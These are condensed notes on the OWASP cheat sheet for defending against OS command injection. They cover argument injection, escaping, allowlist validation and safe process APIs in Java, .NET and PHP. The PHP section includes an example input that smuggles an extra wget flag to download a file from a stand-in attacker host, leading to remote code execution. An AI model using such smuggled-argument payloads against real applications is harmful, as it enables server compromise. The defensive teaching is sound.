# OWASP - OS Command Injection Defense Cheat Sheet
Source: https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html
Scraped: 2026-11-29 | CWE-77

## Core
Command injection = app builds a system command from externally-influenced input without neutralizing special elements. `calc & echo "test"` changes the intended command. Worse without least-privilege.

## Argument injection (attacker value: when command separators are escaped)
"Every OS Command Injection is also an Argument Injection." If input is escaped for `&`/`|`/`;` etc. (`system("curl ".escape($url))`), you can't run OTHER commands - but you CAN pass an extra ARGUMENT: `escape("--help")` -> runs `curl --help`. Impact: info disclosure -> critical RCE depending on the binary.

## Primary defenses
1. **Avoid OS commands** - use built-in library functions (mkdir() not system("mkdir")). Preferred.
2. **Escape per-OS** - PHP escapeshellarg() wraps input in single quotes so `& echo "hello"` becomes one argument. NOTE: escapeshellarg prevents command injection but attacker can still pass ONE argument (so argument injection may remain).
3. **Parameterization + input validation**:
   - Layer 1 parameterization: structured mechanisms separating data from command.
   - Layer 2 validation: validate COMMANDS against an allowlist; validate ARGUMENTS via positive allowlist or allowlist regex `^[a-z0-9]{3,10}$` (no metacharacters, bounded length). Metacharacters to exclude: `& | ; $ > < \` \ ! ' " ( )`.
   - `--` ends option parsing (but for curl, later args are still URL operands - `--` does NOT prevent extra transfers; pass one validated URL as one arg, use `--globoff` to disable URL globbing). Apply SSRF protections too.
Additional: least privilege, isolated single-task accounts.

## Per-language
- **Java**: use ProcessBuilder or Runtime.exec(String[]) - program + each arg as SEPARATE list elements. Runtime.exec(String) is DEPRECATED since Java 18 (splits on whitespace -> an arg with a space becomes multiple tokens = argument injection). KEY: Runtime.exec(String) does NOT invoke a shell and does NOT support shell metacharacters (unlike C system()) - `&`/`|`/`&&` just become literal parameters -> usually a syntax error. (So Java's exec(String[]) is inherently safer than a shell, but exec(String) still enables argument injection.) `ProcessBuilder("C:\\DoStuff.exe -arg1 -arg2")` is WRONG (one element); correct: `ProcessBuilder("TrustedCmd","TrustedArg1","TrustedArg2")`.
- **.NET**: fixed fully-qualified FileName + `UseShellExecute=false`; add each arg via `ProcessStartInfo.ArgumentList`. Never pass untrusted input to cmd.exe/powershell.exe/sh -c. .NET Framework has no ArgumentList -> allowlist values.
- **PHP**: escapeshellarg (one param, no extra params, no other command) vs escapeshellcmd (only intended command, but UNLIMITED params - argument injection stays). Prefer escapeshellarg. Example of escapeshellcmd FAILURE: `wget --directory-prefix=..\temp $url` with `url=--directory-prefix=. http://attacker.com/malicious.php` overrides the dir and achieves RCE; escapeshellarg fixes it (the 2nd flag becomes a quoted string). Also: hardcode the command, hardcode options, validate/restrict input.
